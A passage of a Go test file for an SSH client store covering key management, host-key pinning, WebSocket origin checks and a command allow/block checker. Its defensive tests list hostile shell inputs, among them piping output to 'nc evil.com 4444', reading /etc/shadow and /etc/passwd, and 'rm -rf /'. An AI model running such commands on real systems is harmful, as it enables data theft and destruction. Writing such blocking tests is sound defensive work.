package sshclient

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/binary"
	"encoding/pem"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/gorilla/websocket"
	"golang.org/x/crypto/ssh"
	"golang.org/x/crypto/ssh/agent"
)

func TestSSHHostPersistenceKeyOnly(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}

	h, err := store.Add(Host{
		Name:    "Prod Node 01",
		Host:    "10.0.10.5",
		Port:    2222,
		User:    "deploy",
		KeyPath: "~/.ssh/id_ed25519",
	})
	if err != nil {
		t.Fatalf("Add: %v", err)
	}
	if h.ID == "" || h.Port != 2222 {
		t.Fatalf("unexpected host: %+v", h)
	}

	raw, err := os.ReadFile(store.filePath)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(strings.ToLower(string(raw)), "password") {
		t.Fatalf("hosts.json must never contain password fields: %s", string(raw))
	}

	// Reload
	store2, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	if len(store2.List()) != 1 || store2.List()[0].Name != "Prod Node 01" {
		t.Fatalf("expected persisted host on reload, got %+v", store2.List())
	}
}

func TestGenerateEd25519Key(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}

	key, err := store.GenerateEd25519Key("Prod Deploy Key", "deploy@zenit")
	if err != nil {
		t.Fatalf("GenerateEd25519Key: %v", err)
	}
	if key.ID == "" || key.Name != "Prod Deploy Key" || !key.Managed {
		t.Fatalf("unexpected key metadata: %+v", key)
	}
	if key.Algorithm != "ssh-ed25519" {
		t.Fatalf("expected ssh-ed25519 algorithm, got %q", key.Algorithm)
	}
	if !strings.HasPrefix(key.PublicKey, "ssh-ed25519 ") || !strings.HasSuffix(key.PublicKey, " deploy@zenit") {
		t.Fatalf("unexpected public key format: %q", key.PublicKey)
	}
	if !strings.HasPrefix(key.Fingerprint, "SHA256:") {
		t.Fatalf("expected SHA256 fingerprint, got %q", key.Fingerprint)
	}

	// Verify 0600 permissions on private key file
	info, err := os.Stat(key.PrivateKeyPath)
	if err != nil {
		t.Fatalf("stat private key: %v", err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Fatalf("expected private key permissions 0600, got %04o", perm)
	}

	// Verify private key parses cleanly and matches public key + fingerprint
	privRaw, err := os.ReadFile(key.PrivateKeyPath)
	if err != nil {
		t.Fatalf("read private key: %v", err)
	}
	signer, err := ssh.ParsePrivateKey(privRaw)
	if err != nil {
		t.Fatalf("ParsePrivateKey failed: %v", err)
	}
	pubParsed, comment, _, _, err := ssh.ParseAuthorizedKey([]byte(key.PublicKey))
	if err != nil {
		t.Fatalf("ParseAuthorizedKey failed: %v", err)
	}
	if comment != "deploy@zenit" {
		t.Fatalf("expected comment deploy@zenit, got %q", comment)
	}
	if ssh.FingerprintSHA256(signer.PublicKey()) != key.Fingerprint || ssh.FingerprintSHA256(pubParsed) != key.Fingerprint {
		t.Fatalf("fingerprint mismatch between private key, public key, and metadata")
	}

	// Verify private key bytes NEVER leak into ssh_keys.json
	keysJSON, err := os.ReadFile(store.keysFile)
	if err != nil {
		t.Fatalf("read ssh_keys.json: %v", err)
	}
	keysJSONStr := string(keysJSON)
	if strings.Contains(keysJSONStr, "PRIVATE KEY") {
		t.Fatalf("ssh_keys.json must NEVER contain PRIVATE KEY headers: %s", keysJSONStr)
	}
	// Check non-header lines of private key PEM are absent from ssh_keys.json
	for _, line := range strings.Split(strings.TrimSpace(string(privRaw)), "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "-----") {
			continue
		}
		if strings.Contains(keysJSONStr, line) {
			t.Fatalf("ssh_keys.json leaked private key content line %q", line)
		}
	}

	// Reload from disk and verify persistence
	store2, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	reloaded, ok := store2.GetKey(key.ID)
	if !ok || reloaded.Fingerprint != key.Fingerprint {
		t.Fatalf("expected key to persist on reload, got ok=%v key=%+v", ok, reloaded)
	}

	// DeleteKey removes managed private key file
	if err := store2.DeleteKey(key.ID); err != nil {
		t.Fatalf("DeleteKey: %v", err)
	}
	if _, err := os.Stat(key.PrivateKeyPath); !os.IsNotExist(err) {
		t.Fatalf("expected managed private key file to be removed on DeleteKey, stat err=%v", err)
	}
}

func makeTestEd25519PEM(t *testing.T, comment string) (pemText string, pubLine string, fingerprint string) {
	t.Helper()
	pub, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	block, err := ssh.MarshalPrivateKey(priv, comment)
	if err != nil {
		t.Fatal(err)
	}
	sshPub, err := ssh.NewPublicKey(pub)
	if err != nil {
		t.Fatal(err)
	}
	pubStr := strings.TrimSpace(string(ssh.MarshalAuthorizedKey(sshPub)))
	if comment != "" {
		pubStr += " " + comment
	}
	return string(pem.EncodeToMemory(block)), pubStr, ssh.FingerprintSHA256(sshPub)
}

func TestImportKeyPEMAndFilePath(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}

	// 1. Import via raw PEM content
	pemContent, _, expectedFP := makeTestEd25519PEM(t, "imported-pem@zenit")
	importedPEM, err := store.ImportKey("Imported PEM Key", pemContent, "")
	if err != nil {
		t.Fatalf("ImportKey (PEM): %v", err)
	}
	if !importedPEM.Managed {
		t.Fatalf("expected PEM-imported key to be managed")
	}
	if importedPEM.Algorithm != "ssh-ed25519" || importedPEM.Fingerprint != expectedFP {
		t.Fatalf("unexpected imported PEM key metadata: %+v", importedPEM)
	}
	info, err := os.Stat(importedPEM.PrivateKeyPath)
	if err != nil {
		t.Fatalf("stat managed imported key: %v", err)
	}
	if info.Mode().Perm() != 0o600 {
		t.Fatalf("expected 0600 permissions for imported key, got %04o", info.Mode().Perm())
	}

	// Ensure PEM bytes did not leak into ssh_keys.json
	keysJSON, err := os.ReadFile(store.keysFile)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(keysJSON), "PRIVATE KEY") {
		t.Fatalf("ssh_keys.json leaked private key marker after PEM import")
	}

	// 2. Import via existing local file path (with companion .pub file)
	extDir := t.TempDir()
	extPath := filepath.Join(extDir, "id_ed25519_ext")
	extPEM, extPub, extFP := makeTestEd25519PEM(t, "external-file@zenit")
	if err := os.WriteFile(extPath, []byte(extPEM), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(extPath+".pub", []byte(extPub+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	importedFile, err := store.ImportKey("External Local Key", "", extPath)
	if err != nil {
		t.Fatalf("ImportKey (file path): %v", err)
	}
	if importedFile.Managed {
		t.Fatalf("expected file-path imported key to be unmanaged")
	}
	if importedFile.PrivateKeyPath != extPath {
		t.Fatalf("expected PrivateKeyPath=%q, got %q", extPath, importedFile.PrivateKeyPath)
	}
	if importedFile.Fingerprint != extFP {
		t.Fatalf("expected fingerprint %q, got %q", extFP, importedFile.Fingerprint)
	}
	if !strings.Contains(importedFile.PublicKey, "external-file@zenit") {
		t.Fatalf("expected companion .pub comment to be preserved, got %q", importedFile.PublicKey)
	}

	// Deleting unmanaged key must NOT remove the external file on disk
	if err := store.DeleteKey(importedFile.ID); err != nil {
		t.Fatalf("DeleteKey (unmanaged): %v", err)
	}
	if _, err := os.Stat(extPath); err != nil {
		t.Fatalf("unmanaged external key file should not be deleted: %v", err)
	}

	// Invalid PEM must be rejected
	if _, err := store.ImportKey("Broken Key", "not-a-valid-pem", ""); err == nil {
		t.Fatalf("expected error for invalid PEM input")
	}

	// Path traversal and NUL bytes in existingPath must be rejected
	if _, err := store.ImportKey("Traversal Key", "", extDir+"/../"+filepath.Base(extDir)+"/id_ed25519_ext"); err == nil {
		t.Fatalf("expected error for traversal existingPath")
	}
	if _, err := store.ImportKey("NUL Key", "", extPath+"\x00.pub"); err == nil {
		t.Fatalf("expected error for NUL byte existingPath")
	}
}

func TestUpsertGroupAndResolveHostKeyPathInheritance(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}

	groupKey, err := store.GenerateEd25519Key("Daemon Group Key", "daemon@zenit")
	if err != nil {
		t.Fatal(err)
	}
	hostKey, err := store.GenerateEd25519Key("Dedicated Host Key", "host@zenit")
	if err != nil {
		t.Fatal(err)
	}

	// Host without KeyID (should inherit group's DefaultKeyID once added to group)
	hInherit, err := store.Add(Host{
		Name:    "Daemon Node A",
		Host:    "10.0.20.1",
		Port:    22,
		User:    "zenit",
		KeyPath: "~/.ssh/fallback_key",
	})
	if err != nil {
		t.Fatal(err)
	}

	// Host with explicit KeyID (should override group's DefaultKeyID)
	hExplicit, err := store.Add(Host{
		Name:  "Daemon Node B",
		Host:  "10.0.20.2",
		Port:  22,
		User:  "zenit",
		KeyID: hostKey.ID,
	})
	if err != nil {
		t.Fatal(err)
	}

	// Host outside any group with only KeyPath
	hFallback, err := store.Add(Host{
		Name:    "Standalone Node",
		Host:    "10.0.20.3",
		Port:    22,
		User:    "root",
		KeyPath: "/tmp/custom_id_ed25519",
	})
	if err != nil {
		t.Fatal(err)
	}

	grp, err := store.UpsertGroup(SSHGroup{
		Name:         "Daemon Nodes",
		Description:  "Production game-server daemons",
		DefaultKeyID: groupKey.ID,
		HostIDs:      []string{hInherit.ID, hExplicit.ID},
		AccessMode:   AccessReadOnly,
	})
	if err != nil {
		t.Fatalf("UpsertGroup: %v", err)
	}
	if grp.ID == "" || grp.AccessMode != AccessReadOnly {
		t.Fatalf("unexpected group: %+v", grp)
	}

	// Reload hInherit so its synced GroupIDs are reflected
	reloadedInherit, ok := store.Get(hInherit.ID)
	if !ok {
		t.Fatal("host not found")
	}
	if len(reloadedInherit.GroupIDs) != 1 || reloadedInherit.GroupIDs[0] != grp.ID {
		t.Fatalf("expected host GroupIDs to sync with UpsertGroup, got %+v", reloadedInherit.GroupIDs)
	}

	// 1. Inherited key from group's DefaultKeyID
	resolvedPath, label := store.ResolveHostKeyPath(reloadedInherit)
	if resolvedPath != groupKey.PrivateKeyPath {
		t.Fatalf("expected inherited group key path %q, got %q", groupKey.PrivateKeyPath, resolvedPath)
	}
	if !strings.Contains(label, groupKey.Name) || !strings.Contains(label, grp.Name) {
		t.Fatalf("expected label to reference group key and group name, got %q", label)
	}

	// 2. Host with explicit KeyID overrides group's DefaultKeyID
	reloadedExplicit, _ := store.Get(hExplicit.ID)
	explicitPath, explicitLabel := store.ResolveHostKeyPath(reloadedExplicit)
	if explicitPath != hostKey.PrivateKeyPath || explicitLabel != hostKey.Name {
		t.Fatalf("expected host KeyID to take precedence: got path=%q label=%q", explicitPath, explicitLabel)
	}

	// 3. Fallback to Host.KeyPath when neither KeyID nor group DefaultKeyID is present
	fallbackPath, _ := store.ResolveHostKeyPath(hFallback)
	if fallbackPath != "/tmp/custom_id_ed25519" {
		t.Fatalf("expected Host.KeyPath fallback, got %q", fallbackPath)
	}

	// 4. Reload from disk and verify group persistence
	store2, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	persistedGrp, ok := store2.GetGroup(grp.ID)
	if !ok || persistedGrp.DefaultKeyID != groupKey.ID || len(persistedGrp.HostIDs) != 2 {
		t.Fatalf("group did not persist cleanly: ok=%v grp=%+v", ok, persistedGrp)
	}
}

func TestCheckGroupCommandAllowed(t *testing.T) {
	roGroup := SSHGroup{
		Name:       "Prod ReadOnly",
		AccessMode: AccessReadOnly,
	}

	// Read-only MUST allow diagnostic commands
	allowedReadOnly := []string{
		"uname -a",
		"journalctl -u zenit --no-pager -n 50",
		"docker ps",
		"uptime",
		"df -h",
	}
	for _, cmd := range allowedReadOnly {
		if err := CheckGroupCommandAllowed(roGroup, cmd); err != nil {
			t.Errorf("read-only group should allow %q, got error: %v", cmd, err)
		}
	}

	// Read-only MUST block mutating commands & redirects
	blockedReadOnly := []string{
		"rm -rf /tmp/test",
		"systemctl restart zenit-daemon",
		"systemctl stop nginx",
		"echo hacked > /etc/hosts",
		"echo more >> /var/log/syslog",
		"chmod 777 /tmp/a",
		"sed -i 's/a/b/' /etc/app.conf",
	}
	for _, cmd := range blockedReadOnly {
		if err := CheckGroupCommandAllowed(roGroup, cmd); err == nil {
			t.Errorf("read-only group MUST block %q, but it was allowed", cmd)
		}
	}

	// Read-write allows service restarts, but STILL blocks global catastrophic patterns
	rwGroup := SSHGroup{
		Name:            "Staging Ops",
		AccessMode:      AccessReadWrite,
		BlockedCommands: []string{"drop database", "kubectl delete"},
	}
	if err := CheckGroupCommandAllowed(rwGroup, "systemctl restart zenit-daemon"); err != nil {
		t.Errorf("read-write group should allow systemctl restart, got: %v", err)
	}
	if err := CheckGroupCommandAllowed(rwGroup, "rm -rf /"); err == nil {
		t.Errorf("global safety rule MUST still block 'rm -rf /' in read-write mode")
	}
	if err := CheckGroupCommandAllowed(rwGroup, "psql -c 'DROP DATABASE prod'"); err == nil {
		t.Errorf("group blockedCommands MUST block 'DROP DATABASE' case-insensitively")
	}
	if err := CheckGroupCommandAllowed(rwGroup, "kubectl delete pod api-1"); err == nil {
		t.Errorf("group blockedCommands MUST block 'kubectl delete'")
	}

	// Allowlist enforcement
	allowlistGroup := SSHGroup{
		Name:            "Strict Diagnostics",
		AccessMode:      AccessReadOnly,
		AllowedCommands: []string{"journalctl ", "docker ps", "uname "},
	}
	if err := CheckGroupCommandAllowed(allowlistGroup, "journalctl -u zenit -n 20"); err != nil {
		t.Errorf("allowlisted command should pass: %v", err)
	}
	if err := CheckGroupCommandAllowed(allowlistGroup, "docker ps --format table"); err != nil {
		t.Errorf("allowlisted command should pass: %v", err)
	}
	if err := CheckGroupCommandAllowed(allowlistGroup, "cat /etc/passwd"); err == nil {
		t.Errorf("non-allowlisted command 'cat /etc/passwd' MUST be blocked")
	}
	if err := CheckGroupCommandAllowed(allowlistGroup, "   "); err == nil {
		t.Errorf("empty command MUST be rejected")
	}
}

func TestRenderAgentSSHContext(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}

	key, err := store.GenerateEd25519Key("Infra Vault Key", "infra@zenit")
	if err != nil {
		t.Fatal(err)
	}
	privRaw, err := os.ReadFile(key.PrivateKeyPath)
	if err != nil {
		t.Fatal(err)
	}

	host, err := store.Add(Host{
		Name: "Edge Node 01",
		Host: "192.168.50.10",
		Port: 2222,
		User: "ops",
	})
	if err != nil {
		t.Fatal(err)
	}

	grp, err := store.UpsertGroup(SSHGroup{
		Name:            "Edge Infrastructure",
		Description:     "EU edge relays",
		DefaultKeyID:    key.ID,
		HostIDs:         []string{host.ID},
		AccessMode:      AccessReadOnly,
		AllowedCommands: []string{"uname", "journalctl"},
		BlockedCommands: []string{"reboot"},
	})
	if err != nil {
		t.Fatal(err)
	}

	// Empty / unknown group IDs return empty string
	if got := store.RenderAgentSSHContext(nil, "ws-1", "daemon"); got != "" {
		t.Fatalf("expected empty context for nil groupIDs, got %q", got)
	}
	if got := store.RenderAgentSSHContext([]string{"sshgrp-missing"}, "ws-1", "daemon"); got != "" {
		t.Fatalf("expected empty context for unknown group, got %q", got)
	}

	ctx := store.RenderAgentSSHContext([]string{grp.ID}, "ws-42", "daemon")

	expectedSubstrings := []string{
		"Edge Infrastructure",
		grp.ID,
		host.ID,
		"read-only",
		"ops@192.168.50.10:2222",
		key.Name,
		"POST /api/workspaces/ws-42/layers/daemon/ssh-exec",
		"/ssh-exec",
		"MCP",
		"uname",
		"reboot",
	}
	for _, want := range expectedSubstrings {
		if !strings.Contains(ctx, want) {
			t.Errorf("RenderAgentSSHContext missing %q\nFull output:\n%s", want, ctx)
		}
	}

	// Must NEVER emit raw `ssh -i` bypass commands or leak private key paths or PEM content
	for _, forbidden := range []string{"ssh -i", key.PrivateKeyPath, "PRIVATE KEY"} {
		if strings.Contains(ctx, forbidden) {
			t.Fatalf("RenderAgentSSHContext must NEVER include %q\nFull output:\n%s", forbidden, ctx)
		}
	}
	for _, line := range strings.Split(strings.TrimSpace(string(privRaw)), "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "-----") {
			continue
		}
		if strings.Contains(ctx, line) {
			t.Fatalf("RenderAgentSSHContext leaked private key line %q", line)
		}
	}
}

func TestCheckGroupCommandAllowed_ShellMetacharInjection(t *testing.T) {
	injections := []string{
		"ls; rm -rf /",
		"ls; id",
		"cat foo | sh",
		"uptime | nc evil.com 4444",
		"echo $(id)",
		"echo `id`",
		"ls > /tmp/x",
		"ls >/tmp/x",
		"cat < /etc/shadow",
		"ls\nid",
		"ls\rid",
		"uptime && id",
		"uptime || id",
		"uptime &",
		"(id)",
		"journalctl -u zenit; whoami",
		"docker ps | xargs docker rm -f",
		"uname -a $(cat /etc/passwd)",
	}

	roGroup := SSHGroup{
		Name:       "Prod ReadOnly",
		AccessMode: AccessReadOnly,
	}
	allowlistRWGroup := SSHGroup{
		Name:            "Allowlist RW",
		AccessMode:      AccessReadWrite,
		AllowedCommands: []string{"ls", "cat ", "echo ", "uptime", "journalctl ", "docker ps", "uname "},
	}

	for _, payload := range injections {
		if err := CheckGroupCommandAllowed(roGroup, payload); err == nil {
			t.Errorf("read-only group MUST block injection payload %q", payload)
		}
		if err := CheckGroupCommandAllowed(allowlistRWGroup, payload); err == nil {
			t.Errorf("allowlist group MUST block injection payload %q", payload)
		}
	}
}

func TestCheckWSOrigin(t *testing.T) {
	makeReq := func(host, origin, secFetchSite string) *http.Request {
		req, _ := http.NewRequest(http.MethodGet, "http://"+host+"/api/ssh/h1/ws", nil)
		req.Host = host
		if origin != "" {
			req.Header.Set("Origin", origin)
		}
		if secFetchSite != "" {
			req.Header.Set("Sec-Fetch-Site", secFetchSite)
		}
		return req
	}

	allowed := []*http.Request{
		makeReq("127.0.0.1:3333", "", ""),
		makeReq("127.0.0.1:3333", "", "same-origin"),
		makeReq("127.0.0.1:3333", "http://127.0.0.1:3333", "same-origin"),
		makeReq("127.0.0.1:3333", "http://localhost:3333", "same-site"),
		makeReq("localhost:3333", "http://[::1]:3333", "same-site"),
		makeReq("ops.internal.local:8443", "https://ops.internal.local:8443", "same-origin"),
	}
	for i, req := range allowed {
		if !checkWSOrigin(req) {
			t.Errorf("allowed case %d (host=%q origin=%q sec-fetch=%q) was rejected", i, req.Host, req.Header.Get("Origin"), req.Header.Get("Sec-Fetch-Site"))
		}
	}

	rejected := []*http.Request{
		makeReq("127.0.0.1:3333", "https://evil.example", "cross-site"),
		makeReq("127.0.0.1:3333", "http://127.0.0.1:9999", "same-site"),
		makeReq("127.0.0.1:3333", "http://localhost:4200", "same-site"),
		makeReq("127.0.0.1:3333", "", "cross-site"),
		makeReq("127.0.0.1:3333", "javascript:alert(1)", "cross-site"),
		makeReq("127.0.0.1:3333", "null", "cross-site"),
	}
	for i, req := range rejected {
		if checkWSOrigin(req) {
			t.Errorf("rejected case %d (host=%q origin=%q sec-fetch=%q) was unexpectedly allowed", i, req.Host, req.Header.Get("Origin"), req.Header.Get("Sec-Fetch-Site"))
		}
	}
}

func TestHostKeyVerificationTOFUAndKnownHosts(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	// Point known_hosts to an isolated non-existent file inside temp dir for clean TOFU test
	store.knownHostsPath = filepath.Join(dir, "known_hosts")

	h, err := store.Add(Host{
		Name: "App Node",
		Host: "10.0.0.10",
		Port: 22,
		User: "deploy",
	})
	if err != nil {
		t.Fatal(err)
	}

	_, pubLine1, fp1 := makeTestEd25519PEM(t, "host1")
	pub1, _, _, _, err := ssh.ParseAuthorizedKey([]byte(pubLine1))
	if err != nil {
		t.Fatal(err)
	}
	_, pubLine2, _ := makeTestEd25519PEM(t, "attacker")
	pub2, _, _, _, err := ssh.ParseAuthorizedKey([]byte(pubLine2))
	if err != nil {
		t.Fatal(err)
	}

	remote := &net.TCPAddr{IP: net.ParseIP("10.0.0.10"), Port: 22}
	cb := store.hostKeyCallback(h)

	// 1. First connection pins key (TOFU)
	if err := cb("10.0.0.10:22", remote, pub1); err != nil {
		t.Fatalf("expected TOFU first connection to succeed, got: %v", err)
	}
	updated, ok := store.Get(h.ID)
	if !ok || updated.HostKeyFingerprint != fp1 || updated.HostKey == "" {
		t.Fatalf("expected HostKey & HostKeyFingerprint to be persisted after TOFU, got %+v", updated)
	}

	// 2. Subsequent connection with same key succeeds
	if err := cb("10.0.0.10:22", remote, pub1); err != nil {
		t.Fatalf("expected matching pinned key to succeed, got: %v", err)
	}

	// 3. Subsequent connection with different key (MITM) MUST fail hard!
	if err := cb("10.0.0.10:22", remote, pub2); err == nil {
		t.Fatalf("expected MITM mismatched host key to be rejected")
	}

	// 4. known_hosts mismatch rejects even on an unpinned host!
	khFile := filepath.Join(dir, "known_hosts")
	if err := os.WriteFile(khFile, []byte("10.0.0.20 "+strings.TrimSpace(string(ssh.MarshalAuthorizedKey(pub1)))+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	h2, err := store.Add(Host{
		Name: "KnownHost Node",
		Host: "10.0.0.20",
		Port: 22,
		User: "deploy",
	})
	if err != nil {
		t.Fatal(err)
	}
	remote2 := &net.TCPAddr{IP: net.ParseIP("10.0.0.20"), Port: 22}
	cb2 := store.hostKeyCallback(h2)
	if err := cb2("10.0.0.20:22", remote2, pub2); err == nil {
		t.Fatalf("expected known_hosts key mismatch to be rejected")
	}
	if err := cb2("10.0.0.20:22", remote2, pub1); err != nil {
		t.Fatalf("expected known_hosts matching key to succeed, got: %v", err)
	}

	// 5. ResetHostKey clears pinned key so rotated server key can be re-pinned after rebuild
	if err := store.ResetHostKey(h.ID); err != nil {
		t.Fatalf("ResetHostKey: %v", err)
	}
	cleared, ok := store.Get(h.ID)
	if !ok || cleared.HostKey != "" || cleared.HostKeyFingerprint != "" {
		t.Fatalf("expected host key to be cleared after ResetHostKey, got %+v", cleared)
	}
	if err := cb("10.0.0.10:22", remote, pub2); err != nil {
		t.Fatalf("expected re-pinning rotated key after ResetHostKey to succeed, got: %v", err)
	}
	if err := store.ResetHostKey("ssh-missing"); err == nil {
		t.Fatal("expected error when ResetHostKey called on unknown host")
	}
}

func TestUpdateHostPreservesOmittedKeyIDAndDescription(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	key, err := store.GenerateEd25519Key("Vault Key", "vault@zenit")
	if err != nil {
		t.Fatal(err)
	}
	h, err := store.Add(Host{
		Name:        "App Node",
		Host:        "10.0.1.5",
		Port:        22,
		User:        "deploy",
		KeyID:       key.ID,
		Description: "Primary production node",
	})
	if err != nil {
		t.Fatal(err)
	}

	// Partial update changing only Name must NOT wipe KeyID or Description
	updated, err := store.UpdateHost(h.ID, Host{Name: "App Node Renamed"})
	if err != nil {
		t.Fatalf("UpdateHost: %v", err)
	}
	if updated.Name != "App Node Renamed" {
		t.Fatalf("expected updated name, got %q", updated.Name)
	}
	if updated.KeyID != key.ID {
		t.Fatalf("UpdateHost wiped KeyID: got %q, want %q", updated.KeyID, key.ID)
	}
	if updated.Description != "Primary production node" {
		t.Fatalf("UpdateHost wiped Description: got %q", updated.Description)
	}
}

func TestCheckGroupCommandAllowed_BoundariesAndHardening(t *testing.T) {
	roGroup := SSHGroup{
		Name:       "Prod RO",
		AccessMode: AccessReadOnly,
	}

	// Former false positives MUST now be allowed in read-only mode
	for _, safe := range []string{
		"cat /etc/passwd",
		"systemctl status reboot-guard",
		"grep reboot-guard /var/log/syslog",
		"docker ps --filter name=stop-helper",
		"kubectl -n prod get pods",
		"git status",
		"git -C /srv/app log -n 5",
		"sed -n '1,10p' /etc/hosts",
	} {
		if err := CheckGroupCommandAllowed(roGroup, safe); err != nil {
			t.Errorf("read-only group should allow %q (no false positive), got: %v", safe, err)
		}
	}

	// Mutating commands and wrapper/path bypasses MUST be blocked in read-only mode
	for _, blocked := range []string{
		"sudo ls",
		"touch /tmp/a",
		"mkdir /tmp/newdir",
		"unlink /tmp/a",
		"truncate -s 0 /var/log/app.log",
		"docker rm c1",
		"docker stop c1",
		"docker compose down",
		"kubectl delete pod api-1",
		"kubectl -n prod delete deployment api",
		"git push origin main",
		"git -C /srv/app push",
		"/bin/rm /tmp/a",
		"/usr/sbin/reboot",
		"passwd root",
		"env rm /tmp/a",
		"timeout 5 touch /tmp/a",
		"sed -ri 's/a/b/' /tmp/f",
		"find /tmp -delete",
	} {
		if err := CheckGroupCommandAllowed(roGroup, blocked); err == nil {
			t.Errorf("read-only group MUST block %q, but it was allowed", blocked)
		}
	}

	// AllowedCommands MUST enforce word boundaries
	allowGrp := SSHGroup{
		Name:            "WordBoundary",
		AccessMode:      AccessReadWrite,
		AllowedCommands: []string{"ls", "ps", "docker ps"},
	}
	for _, okCmd := range []string{"ls", "ls -la", "ps aux", "docker ps", "docker ps -a"} {
		if err := CheckGroupCommandAllowed(allowGrp, okCmd); err != nil {
			t.Errorf("allowlist should accept %q, got: %v", okCmd, err)
		}
	}
	for _, badCmd := range []string{"lsof -i", "psql -c 'select 1'", "docker psa"} {
		if err := CheckGroupCommandAllowed(allowGrp, badCmd); err == nil {
			t.Errorf("allowlist MUST reject non-word-boundary command %q", badCmd)
		}
	}
}

func TestSplitValidUTF8Prefix(t *testing.T) {
	// Split a string containing 2-byte (ä), 3-byte (€), and 4-byte (🚀) UTF-8 runes across every possible boundary
	sample := []byte("hello ä € 🚀 world!")
	for chunkSize := 1; chunkSize <= 5; chunkSize++ {
		var out bytes.Buffer
		var pending []byte
		for i := 0; i < len(sample); i += chunkSize {
			end := i + chunkSize
			if end > len(sample) {
				end = len(sample)
			}
			combined := append(append([]byte(nil), pending...), sample[i:end]...)
			valid, rem := splitValidUTF8Prefix(combined)
			if len(valid) > 0 {
				if !utf8.Valid(valid) {
					t.Fatalf("chunkSize=%d produced invalid UTF-8 chunk: %x", chunkSize, valid)
				}
				out.Write(valid)
			}
			pending = append([]byte(nil), rem...)
		}
		if len(pending) > 0 {
			out.Write(pending)
		}
		if out.String() != string(sample) {
			t.Fatalf("chunkSize=%d reassembled %q, want %q", chunkSize, out.String(), string(sample))
		}
	}
}

func startInProcessSSHServer(t *testing.T, authorizedPub ssh.PublicKey, onShell func(ch ssh.Channel, ptyCols, ptyRows uint32, keepalives *atomic.Int32) int) (addr string, hostPub ssh.PublicKey, cleanup func()) {
	t.Helper()
	_, hostPriv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	hostSigner, err := ssh.NewSignerFromKey(hostPriv)
	if err != nil {
		t.Fatal(err)
	}

	cfg := &ssh.ServerConfig{
		PublicKeyCallback: func(_ ssh.ConnMetadata, key ssh.PublicKey) (*ssh.Permissions, error) {
			if bytes.Equal(key.Marshal(), authorizedPub.Marshal()) {
				return &ssh.Permissions{}, nil
			}
			return nil, os.ErrPermission
		},
	}
	cfg.AddHostKey(hostSigner)

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}

	var keepalives atomic.Int32
	var wg sync.WaitGroup
	wg.Add(1)
	go func() {
		defer wg.Done()
		for {
			raw, acceptErr := ln.Accept()
			if acceptErr != nil {
				return
			}
			wg.Add(1)
			go func(c net.Conn) {
				defer wg.Done()
				defer c.Close()
				sConn, chans, reqs, hsErr := ssh.NewServerConn(c, cfg)
				if hsErr != nil {
					return
				}
				defer sConn.Close()

				go func() {
					for req := range reqs {
						if req.Type == "keepalive@openssh.com" {
							keepalives.Add(1)
						}
						if req.WantReply {
							_ = req.Reply(true, nil)
						}
					}
				}()

				for newCh := range chans {
					if newCh.ChannelType() != "session" {
						_ = newCh.Reject(ssh.UnknownChannelType, "unsupported")
						continue
					}
					ch, chReqs, chErr := newCh.Accept()
					if chErr != nil {
						return
					}
					go func() {
						defer ch.Close()
						var cols, rows uint32
						for req := range chReqs {
							switch req.Type {
							case "pty-req":
								// RFC 4254: string term, uint32 width(cols), uint32 height(rows)
								if len(req.Payload) >= 4 {
									termLen := binary.BigEndian.Uint32(req.Payload[:4])
									off := 4 + int(termLen)
									if len(req.Payload) >= off+8 {
										cols = binary.BigEndian.Uint32(req.Payload[off : off+4])
										rows = binary.BigEndian.Uint32(req.Payload[off+4 : off+8])
									}
								}
								_ = req.Reply(true, nil)
							case "shell":
								_ = req.Reply(true, nil)
								exitStatus := 0
								if onShell != nil {
									exitStatus = onShell(ch, cols, rows, &keepalives)
								}
								var statusPayload [4]byte
								binary.BigEndian.PutUint32(statusPayload[:], uint32(exitStatus))
								_, _ = ch.SendRequest("exit-status", false, statusPayload[:])
								return
							case "exec":
								_ = req.Reply(true, nil)
								var cmdStr string
								if len(req.Payload) >= 4 {
									n := binary.BigEndian.Uint32(req.Payload[:4])
									if len(req.Payload) >= 4+int(n) {
										cmdStr = string(req.Payload[4 : 4+n])
									}
								}
								_, _ = ch.Write([]byte("ran:" + cmdStr + "\n"))
								var statusPayload [4]byte
								_, _ = ch.SendRequest("exit-status", false, statusPayload[:])
								return
							default:
								if req.WantReply {
									_ = req.Reply(true, nil)
								}
							}
						}
					}()
				}
			}(raw)
		}
	}()

	return ln.Addr().String(), hostSigner.PublicKey(), func() {
		_ = ln.Close()
		wg.Wait()
	}
}

func TestHandleTerminalWS_CleanExitUTF8KeepaliveAndPTYSize(t *testing.T) {
	origInterval := sshKeepaliveInterval
	sshKeepaliveInterval = 40 * time.Millisecond
	defer func() { sshKeepaliveInterval = origInterval }()

	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
